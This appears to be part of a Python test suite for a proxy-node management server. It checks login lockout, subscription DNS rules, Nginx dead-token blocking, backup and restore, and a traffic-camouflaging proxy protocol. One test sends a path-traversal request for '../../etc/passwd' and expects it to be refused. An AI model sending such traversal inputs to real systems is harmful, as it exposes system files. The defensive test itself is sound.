            headers={"X-Forwarded-For": "198.51.100.144"},
        )
        self.assertEqual(st_right_nocap, 401)
        self.assertTrue(json.loads(raw_rn.decode("utf-8")).get("require_captcha"))

        # Accumulate up to 10 total failures across rotating IPs -> 11th IP hits account-level 429 lock!
        for k in range(6):
            self._request(
                "POST",
                "/api/node-mgr/user/login",
                body={"username": "lock_target", "password": "wrong"},
                headers={"X-Forwarded-For": f"198.51.100.{150 + k}"},
            )
        st_acct_429, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "lock_target", "password": "RealStrongPassword9!"},
            headers={"X-Forwarded-For": "198.51.100.250"},
        )
        self.assertEqual(st_acct_429, 429)

        # Reset configs back cleanly
        self._request(
            "POST",
            "/api/node-mgr/system/configs",
            body={"registration_enabled": False, "register_smtp_hourly_limit": 50},
            headers=adm_hdrs,
        )

        # Verify Admin SPA & User Portal UI include anti-bruteforce controls
        with open(os.path.join(REPO_ROOT, "admin-spa", "index.html"), "r", encoding="utf-8") as f:
            adm_html = f.read()
        for token in (
            'id="cfgRegCaptchaEnabled"',
            'id="cfgBlockDisposableEmail"',
            'id="cfgLoginCaptchaMode"',
            'id="cfgSmtpHourlyLimit"',
            'id="cfgAuthLockoutMinutes"',
        ):
            self.assertIn(token, adm_html)

        with open(os.path.join(REPO_ROOT, "user-portal", "index.html"), "r", encoding="utf-8") as f:
            portal_html = f.read()
        for token in (
            'id="loginCaptchaBox"',
            'id="loginCaptchaImg"',
            'id="regCaptchaRow"',
            'id="regCaptchaImg"',
            "function refreshPortalCaptcha",
        ):
            self.assertIn(token, portal_html)

    def test_corporate_intranet_dns_and_fake_ip_filter_optimization(self):
        adm_hdrs = {"X-Forwarded-For": "203.0.113.88", "X-Admin-Token": self.admin_key}
        pub_hdrs = {"X-Forwarded-For": "198.51.100.77"}
        _, _, orig_raw = self._request("GET", "/api/node-mgr/sub/rules", headers=adm_hdrs)
        orig_rules = json.loads(orig_raw.decode("utf-8"))["rules"]

        try:
            # 1. Enable corporate intranet_mode with custom DIRECT domains in classic profile
            test_payload = dict(orig_rules)
            test_payload.update({
                "rule_profile": "classic",
                "split_dns": True,
                "intranet_mode": True,
                "intranet_dns": "",
                "custom_rules": "DOMAIN,oa.corp.cn,DIRECT\nDOMAIN-SUFFIX,intranet.example.com,DIRECT\nDOMAIN-SUFFIX,google.com,PROXY",
            })
            st_save, _, _ = self._request("POST", "/api/node-mgr/sub/rules", body=test_payload, headers=adm_hdrs)
            self.assertEqual(st_save, 200)

            st_y, _, raw_y = self._request("GET", f"/sub/{self.sub_token}?format=clash", headers=pub_hdrs)
            self.assertEqual(st_y, 200)
            yaml_txt = raw_y.decode("utf-8")
            self.assertIn("use-system-hosts: true", yaml_txt)
            self.assertIn('"geosite:private"', yaml_txt)
            self.assertIn('"geosite:cn"', yaml_txt)
            self.assertIn("oa.corp.cn", yaml_txt)
            self.assertIn("+.intranet.example.com", yaml_txt)
            self.assertIn('"oa.corp.cn,+.intranet.example.com":\n      - system', yaml_txt)
            self.assertIn('"geosite:cn":\n      - system', yaml_txt)
            self.assertIn("direct-nameserver-follow-policy: true", yaml_txt)
            self.assertIn("https://1.1.1.1/dns-query#PROXY", yaml_txt)
            self.assertNotIn('"geosite:geolocation-!cn":', yaml_txt)

            # 2. Switch to myclash_full with explicit intranet_dns IP
            test_payload["rule_profile"] = "myclash_full"
            test_payload["intranet_dns"] = "10.88.0.10"
            self._request("POST", "/api/node-mgr/sub/rules", body=test_payload, headers=adm_hdrs)
            _, _, raw_mc = self._request("GET", f"/sub/{self.sub_token}?format=clash", headers=pub_hdrs)
            mc_txt = raw_mc.decode("utf-8")
            self.assertIn("'oa.corp.cn'", mc_txt)
            self.assertIn("'+.intranet.example.com'", mc_txt)
            self.assertIn('"rule-set:private": 10.88.0.10', mc_txt)
            self.assertIn('"rule-set:cn": [\'10.88.0.10\']', mc_txt)

            # 3. Admin SPA exposes intranet_mode & intranet_dns controls
            with open(os.path.join(REPO_ROOT, "admin-spa", "index.html"), "r", encoding="utf-8") as f:
                adm_html = f.read()
            self.assertIn('id="intranet_mode"', adm_html)
            self.assertIn('id="intranet_dns"', adm_html)
        finally:
            self._request("POST", "/api/node-mgr/sub/rules", body=orig_rules, headers=adm_hdrs)

    def test_401_watchdog_long_window_and_dead_token_nginx_blocking(self):
        from unittest.mock import patch

        db_ops = self.srv_mod.db_ops
        nginx_conf_tmp = os.path.join(self.tmpdir, "komari_dead_tokens.conf")
        nginx_log_tmp = os.path.join(self.tmpdir, "nginx_access.log")

        with patch.dict(os.environ, {
            "KOMARI_NGINX_DEAD_TOKENS_CONF": nginx_conf_tmp,
            "KOMARI_NGINX_ACCESS_LOG": nginx_log_tmp,
        }):
            # 1. Active server tokens must never be added to Nginx dead-token map
            self.assertFalse(db_ops.block_dead_agent_token("agent-tok-1"))

            # 2. Slow 10s poller (6 fails/min, 12 fails in <300s) from deleted IP triggers long-window block
            db_ops._token_fail_tracker.clear()
            db_ops._dead_token_fail_tracker.clear()
            with patch.object(db_ops, "_is_valid_public_ip", return_value=True), \
                 patch.object(db_ops, "block_ip_permanently") as mock_block_ip, \
                 patch.object(db_ops.time, "time", side_effect=[1000.0 + i * 10.0 for i in range(12)]):
                for _ in range(12):
                    db_ops.record_token_failure("198.51.100.233", token="deadpoll123456")
                mock_block_ip.assert_called_once_with("198.51.100.233")

            # 3. Active server IP (203.0.113.10) with dead token never IP-bans host, blocks dead token at Nginx
            db_ops._token_fail_tracker.clear()
            db_ops._dead_token_fail_tracker.clear()
            with patch.object(db_ops, "_is_valid_public_ip", return_value=True), \
                 patch.object(db_ops, "block_ip_permanently") as mock_block_ip:
                for _ in range(13):
                    db_ops.record_token_failure("203.0.113.10", token="deadtok99887766")
                mock_block_ip.assert_not_called()
            self.assertIn("deadtok99887766", db_ops.get_blocked_tokens_list())
            self.assertTrue(os.path.exists(nginx_conf_tmp))
            with open(nginx_conf_tmp, "r", encoding="utf-8") as f:
                map_txt = f.read()
            self.assertIn('"deadtok99887766" 1;', map_txt)
            self.assertNotIn("agent-tok-1", map_txt)

            # 4. Incremental Nginx access log scanner catches /api/clients/v2/rpc 401 floods
            db_ops._nginx_log_cursor["inode"] = None
            db_ops._nginx_log_cursor["offset"] = 0
            db_ops._token_fail_tracker.clear()
            db_ops._dead_token_fail_tracker.clear()
            with open(nginx_log_tmp, "w", encoding="utf-8") as f:
                for i in range(12):
                    f.write(
                        f'203.0.113.20 - - [23/Dec/2026:22:30:{i:02d} +0800] '
                        f'"POST /api/clients/v2/rpc?token=rpcdeadtoken1234 HTTP/2.0" 401 44 "-" "Go-http-client/2.0"\n'
                    )
            with patch.object(db_ops, "block_ip_permanently") as mock_block_ip2:
                cnt = db_ops.scan_nginx_agent_401_log(nginx_log_tmp)
                self.assertEqual(cnt, 12)
                mock_block_ip2.assert_not_called()
            self.assertIn("rpcdeadtoken1234", db_ops.get_blocked_tokens_list())

        # 5. conf/nginx-komari.conf includes valid dead-token early drop directives
        with open(os.path.join(REPO_ROOT, "conf", "nginx-komari.conf"), "r", encoding="utf-8") as f:
            ngx_conf = f.read()
        self.assertIn("if ($komari_dead_qtok = 1) { rewrite ^ /__komari_dead_token last; }", ngx_conf)
        self.assertIn("if ($komari_dead_htok = 1) { rewrite ^ /__komari_dead_token last; }", ngx_conf)
        self.assertIn("location = /__komari_dead_token {", ngx_conf)

    def test_full_disaster_recovery_backup_and_restore(self):
        import tarfile as _tarfile
        import shutil as _shutil
        from unittest.mock import patch

        adm_hdrs = {"X-Forwarded-For": "203.0.113.88", "X-Admin-Token": self.admin_key}
        backup_ops = self.srv_mod.backup_ops

        # Ensure a valid ssh master key exists cleanly
        self.srv_mod.ssh_ops.get_or_create_ssh_master_key()
        key_file = os.path.join(self.srv_mod.config.DATA_DIR, ".ssh_master.key")
        with open(key_file, "rb") as kf:
            orig_key_bytes = kf.read()

        bak_dir_tmp = os.path.join(self.tmpdir, "backups")
        with patch.dict(os.environ, {"KOMARI_BACKUP_DIR": bak_dir_tmp}):
            # 1. Save backup config (disable encryption for plain archive test first)
            st, _, raw = self._request(
                "POST",
                "/api/node-mgr/system/backups/config",
                body={"retain_days": 14, "include_metrics": False, "encrypt_enabled": False},
                headers=adm_hdrs,
            )
            self.assertEqual(st, 200)
            cfg_res = json.loads(raw.decode("utf-8"))
            self.assertTrue(cfg_res["ok"])
            self.assertEqual(cfg_res["configs"]["retain_days"], 14)

            # 2. Trigger full manual disaster-recovery backup
            st, _, raw = self._request(
                "POST",
                "/api/node-mgr/system/backup-now",
                body={"include_metrics": False, "encrypt": False},
                headers=adm_hdrs,
            )
            self.assertEqual(st, 200)
            bak = json.loads(raw.decode("utf-8"))
            self.assertTrue(bak["ok"], bak)
            self.assertTrue(bak["file"].endswith(".tar.gz"))
            self.assertEqual(bak["db_checks"].get("nodes.db"), "ok")
            self.assertEqual(bak["db_checks"].get("komari.db"), "ok")

            # 3. Verify download endpoint and path traversal blocking
            st_dl, _, dl_bytes = self._request(
                "GET",
                f"/api/node-mgr/system/backups/download?file={bak['file']}",
                headers=adm_hdrs,
            )
            self.assertEqual(st_dl, 200)
            self.assertGreater(len(dl_bytes), 500)
            st_trav, _, _ = self._request(
                "GET",
                "/api/node-mgr/system/backups/download?file=../../etc/passwd",
                headers=adm_hdrs,
            )
            self.assertEqual(st_trav, 404)

            # Inspect archive members
            bak_path = backup_ops.resolve_backup_file(bak["file"])
            with _tarfile.open(bak_path, "r:gz") as tf:
                names = tf.getnames()
                self.assertIn("manifest.json", names)
                self.assertIn("db/nodes.db", names)
                self.assertIn("db/komari.db", names)
                self.assertIn("config/system_configs_snapshot.json", names)
                self.assertIn("secrets/ssh_master.key", names)

            # 4. Mutate nodes.db, then restore from archive and verify mutation disappears + pre_restore created
            with sqlite3.connect(self.srv_mod.config.NODES_DB) as conn:
                conn.execute(
                    "INSERT INTO notification_states (state_key, state_val) VALUES ('dr_probe_marker', 'should_vanish')"
                )
                conn.commit()
            with open(key_file, "wb") as kf:
                kf.write(b"corrupted-key")

            st_res, _, raw_res = self._request(
                "POST",
                "/api/node-mgr/system/backups/restore",
                body={"file": bak["file"]},
                headers=adm_hdrs,
            )
            self.assertEqual(st_res, 200, raw_res)
            r_data = json.loads(raw_res.decode("utf-8"))
            self.assertTrue(r_data["ok"])
            self.assertIn("nodes.db", r_data["restored"])
            self.assertIn("komari.db", r_data["restored"])

            with sqlite3.connect(self.srv_mod.config.NODES_DB) as conn:
                row = conn.execute("SELECT state_val FROM notification_states WHERE state_key='dr_probe_marker'").fetchone()
                self.assertIsNone(row)
            with open(key_file, "rb") as kf:
                self.assertEqual(kf.read(), orig_key_bytes)

            st_list, _, raw_list = self._request("GET", "/api/node-mgr/system/backups", headers=adm_hdrs)
            self.assertEqual(st_list, 200)
            listed = json.loads(raw_list.decode("utf-8"))["backups"]
            self.assertTrue(any(x["kind"] == "pre_restore" for x in listed))

            # 5. Encrypted backup & wrong-passphrase rejection when openssl is installed
            if _shutil.which("openssl"):
                self._request(
                    "POST",
                    "/api/node-mgr/system/backups/config",
                    body={"encrypt_enabled": True, "encrypt_passphrase": "StrongPass!2026"},
                    headers=adm_hdrs,
                )
                st_enc, _, raw_enc = self._request(
                    "POST",
                    "/api/node-mgr/system/backup-now",
                    body={"encrypt": True},
                    headers=adm_hdrs,
                )
                self.assertEqual(st_enc, 200)
                enc_bak = json.loads(raw_enc.decode("utf-8"))
                self.assertTrue(enc_bak["encrypted"])
                self.assertTrue(enc_bak["file"].endswith(".tar.gz.enc"))

                st_bad, _, _ = self._request(
                    "POST",
                    "/api/node-mgr/system/backups/restore",
                    body={"file": enc_bak["file"], "passphrase": "WrongPassword"},
                    headers=adm_hdrs,
                )
                self.assertEqual(st_bad, 400)

                st_good, _, raw_good = self._request(
                    "POST",
                    "/api/node-mgr/system/backups/restore",
                    body={"file": enc_bak["file"], "passphrase": "StrongPass!2026"},
                    headers=adm_hdrs,
                )
                self.assertEqual(st_good, 200, raw_good)

                # Reset encryption off cleanly
                self._request(
                    "POST",
                    "/api/node-mgr/system/backups/config",
                    body={"encrypt_enabled": False, "encrypt_passphrase_clear": True},
                    headers=adm_hdrs,
                )

    def test_log_management_and_database_maintenance(self):
        from unittest.mock import patch

        adm_hdrs = {"X-Forwarded-For": "203.0.113.88", "X-Admin-Token": self.admin_key}
        nginx_log_tmp = os.path.join(self.tmpdir, "nginx_logs")
        os.makedirs(nginx_log_tmp, exist_ok=True)
        with open(os.path.join(nginx_log_tmp, "access.log"), "wb") as f:
            f.write(b"x" * 2048)

        # Insert 1 expired (>60 days) and 1 fresh subscription_access_logs row
        with sqlite3.connect(self.srv_mod.config.NODES_DB) as conn:
            conn.execute(
                "INSERT INTO subscription_access_logs (token, sub_name, client_ip, user_agent, format, created_at) "
                "VALUES ('oldtok', 'old', '1.1.1.1', 'curl', 'clash', datetime('now', '-60 days'))"
            )
            conn.execute(
                "INSERT INTO subscription_access_logs (token, sub_name, client_ip, user_agent, format, created_at) "
                "VALUES ('newtok', 'new', '1.1.1.2', 'curl', 'clash', datetime('now'))"
            )
            conn.commit()

        with patch.dict(os.environ, {"KOMARI_NGINX_LOG_DIR": nginx_log_tmp, "KOMARI_SKIP_SYSTEMD": "1"}):
            st, _, raw = self._request("GET", "/api/node-mgr/system/maintenance?check=1", headers=adm_hdrs)
            self.assertEqual(st, 200)
            m = json.loads(raw.decode("utf-8"))
            self.assertTrue(m["ok"])
            self.assertTrue(m["all_db_ok"])
            self.assertEqual(m["logs"]["nginx_bytes"], 2048)
            self.assertEqual(m["databases"]["nodes.db"]["status"], "ok")
            self.assertEqual(m["databases"]["komari.db"]["status"], "ok")

            # Run prune + integrity check
            st_p, _, raw_p = self._request(
                "POST",
                "/api/node-mgr/system/maintenance/run",
                body={"action": "all", "audit_retain_days": 30, "journal_max_mb": 300},
                headers=adm_hdrs,
            )
            self.assertEqual(st_p, 200)
            pr = json.loads(raw_p.decode("utf-8"))
            self.assertTrue(pr["ok"])
            self.assertGreaterEqual(pr["details"]["prune"]["removed"].get("subscription_access_logs", 0), 1)

        with sqlite3.connect(self.srv_mod.config.NODES_DB) as conn:
            toks = [r[0] for r in conn.execute("SELECT token FROM subscription_access_logs WHERE token IN ('oldtok', 'newtok')").fetchall()]
            self.assertNotIn("oldtok", toks)
            self.assertIn("newtok", toks)

        # Verify install-hub.sh configures HTTP/2 and journald cap
        with open(os.path.join(REPO_ROOT, "install-hub.sh"), "r", encoding="utf-8") as f:
            inst_txt = f.read()
        self.assertIn("listen 443 ssl http2;", inst_txt)
        self.assertIn("SystemMaxUse=300M", inst_txt)

    def test_tsubasa_protocol_node_config_subscriptions_and_ui(self):
        adm_hdrs = {"X-Forwarded-For": "203.0.113.88", "X-Admin-Token": self.admin_key}

        # Create an isolated test subscriber so subscription rotation in other tests never affects this test
        st_u, _, raw_u = self._request(
            "POST",
            "/api/node-mgr/sub/users/create",
            body={"name": "tsubasa-test-user", "username": "tsubasau1", "password": "TsubasaUser!99", "traffic_limit_gb": 10},
            headers=adm_hdrs,
        )
        self.assertEqual(st_u, 200, raw_u)
        u_obj = json.loads(raw_u.decode("utf-8"))["user"]
        ts_tok = u_obj["token"]
        ts_uid = u_obj["id"]

        # 1. Create a Tsubasa node with QUIC look + SNI
        st1, _, raw1 = self._request(
            "POST",
            "/api/node-mgr/nodes",
            body={
                "server_uuid": "srv-uuid-1",
                "server_name": "Test-SG",
                "server_ip": "203.0.113.10",
                "protocol": "tsubasa",
                "name": "SG Tsubasa Test",
                "port": 15342,
                "sni": "www.microsoft.com",
                "tsubasa_transport": "faketcp-auto",
                "tsubasa_camo": "quic",
            },
            headers=adm_hdrs,
        )
        self.assertEqual(st1, 200, raw1)
        nid = json.loads(raw1.decode("utf-8"))["id"]

        try:
            # 2. sing-box /api/node-mgr/agent/config must NOT include tsubasa inbound
            st_sb, _, raw_sb = self._request(
                "GET",
                "/api/node-mgr/agent/config",
                headers={"X-Agent-Token": "agent-tok-1"},
            )
            self.assertEqual(st_sb, 200)
            sb_cfg = json.loads(raw_sb.decode("utf-8"))
            self.assertFalse(any(ib.get("listen_port") == 15342 for ib in sb_cfg.get("inbounds", [])))

            # 3. /api/node-mgr/agent/tsubasa-config enforces token + returns ETag/304 + TOML bundle
            st_unauth, _, _ = self._request("GET", "/api/node-mgr/agent/tsubasa-config")
            self.assertEqual(st_unauth, 400)

            st_tsb, hdr_tsb, raw_tsb = self._request(
                "GET",
                "/api/node-mgr/agent/tsubasa-config",
                headers={"X-Agent-Token": "agent-tok-1"},
            )
            self.assertEqual(st_tsb, 200)
            etag = hdr_tsb.get("etag")
            self.assertTrue(etag)
            tsb_bundle = json.loads(raw_tsb.decode("utf-8"))
            self.assertTrue(tsb_bundle["enabled"])
            inst = next(x for x in tsb_bundle["instances"] if x["id"] == nid)
            self.assertEqual(inst["port"], 15342)
            self.assertIn('mode = "server"', inst["exit_toml"])
            self.assertIn("streams = true", inst["exit_toml"])
            self.assertIn("fec = true", inst["exit_toml"])
            self.assertIn("multi = true", inst["exit_toml"])
            self.assertIn('transport = "auto"', inst["exit_toml"])
            self.assertNotIn("\npassword =", inst["exit_toml"])
            self.assertIn('look = "quic"', inst["exit_toml"])
            self.assertIn('look-site = "www.microsoft.com:443"', inst["exit_toml"])
            self.assertIn("obfs = false", inst["exit_toml"])
            self.assertIn("[sub_1]", inst["peers_toml"])
            self.assertIn("[default]", inst["peers_toml"])

            st_304, _, _ = self._request(
                "GET",
                "/api/node-mgr/agent/tsubasa-config",
                headers={"X-Agent-Token": "agent-tok-1", "If-None-Match": etag},
            )
            self.assertEqual(st_304, 304)

            # 4. Subscription endpoints: Yamabiko format, Clash exclusion, Sing-box exclusion
            st_sub, _, raw_sub = self._request(
                "GET",
                f"/sub/{ts_tok}?format=tsubasa",
                headers={"User-Agent": "yamabiko"},
            )
            self.assertEqual(st_sub, 200)
            sub_txt = raw_sub.decode("utf-8")
            self.assertIn("tsubasa://", sub_txt)
            self.assertIn("203.0.113.10:15342", sub_txt)
            self.assertIn("look=quic", sub_txt)
            self.assertIn("sni=www.microsoft.com", sub_txt)
            self.assertNotIn("obfs=tls", sub_txt)
            self.assertIn("transport=faketcp-auto", sub_txt)

            st_cl, _, raw_cl = self._request("GET", f"/sub/{ts_tok}?clash=1")
            self.assertEqual(st_cl, 200)
            self.assertNotIn("15342", raw_cl.decode("utf-8"))

            st_sbc, _, raw_sbc = self._request("GET", f"/sub/{ts_tok}?singbox=1")
            self.assertEqual(st_sbc, 200)
            sb_client = json.loads(raw_sbc.decode("utf-8"))
            self.assertFalse(any(ob.get("server_port") == 15342 for ob in sb_client.get("outbounds", [])))

            # 5. User portal payload & external link parser support tsubasa://
            st_ui, _, raw_ui = self._request("GET", f"/api/node-mgr/user/info?token={ts_tok}")
            self.assertEqual(st_ui, 200)
            ui_data = json.loads(raw_ui.decode("utf-8"))
            self.assertIn("?format=tsubasa", ui_data["user"]["tsubasa_url"])
            ts_node = next(n for n in ui_data["nodes"] if n["id"] == nid)
            self.assertTrue(ts_node["share_link"].startswith("tsubasa://"))
            self.assertNotIn(".0/24", urllib.parse.unquote(ts_node["share_link"]))

            # Admin share link (sub_id=None) must carry [default]'s exact host IP, never network .0/24
            st_adm_n, _, raw_adm_n = self._request("GET", "/api/node-mgr/nodes", headers=adm_hdrs)
            self.assertEqual(st_adm_n, 200)
            adm_ts = next(n for n in json.loads(raw_adm_n.decode("utf-8"))["nodes"] if n["id"] == nid)
            adm_ts_link = urllib.parse.unquote(adm_ts["link"])
            self.assertIn("ip=10.9.", adm_ts_link)
            self.assertNotIn(".0/24", adm_ts_link)

            parsed = self.srv_mod.server_ops.parse_proxy_link(
                "tsubasa://mySecret%21@198.51.100.2:15300?obfs=tls&ip=10.9.0.2/24#HK%20Tsubasa"
            )
            self.assertEqual(parsed["protocol"], "tsubasa")
            self.assertEqual(parsed["server_ip"], "198.51.100.2")
            self.assertEqual(parsed["port"], 15300)
            self.assertEqual(parsed["ws_path"], "obfs")

            # 6. Admin SPA & User Portal UI contain Tsubasa controls
            with open(os.path.join(REPO_ROOT, "admin-spa", "index.html"), "r", encoding="utf-8") as f:
                adm_html = f.read()
            self.assertIn('<option value="tsubasa">', adm_html)
            self.assertIn('id="createNodeTsubasaOpts"', adm_html)
            with open(os.path.join(REPO_ROOT, "user-portal", "index.html"), "r", encoding="utf-8") as f:
                usr_html = f.read()
            self.assertIn("copyTsubasaSub", usr_html)
        finally:
            self._request("DELETE", f"/api/node-mgr/nodes/{nid}", headers=adm_hdrs)
            self._request("POST", "/api/node-mgr/sub/users/delete", body={"id": ts_uid}, headers=adm_hdrs)


if __name__ == "__main__":
    unittest.main()
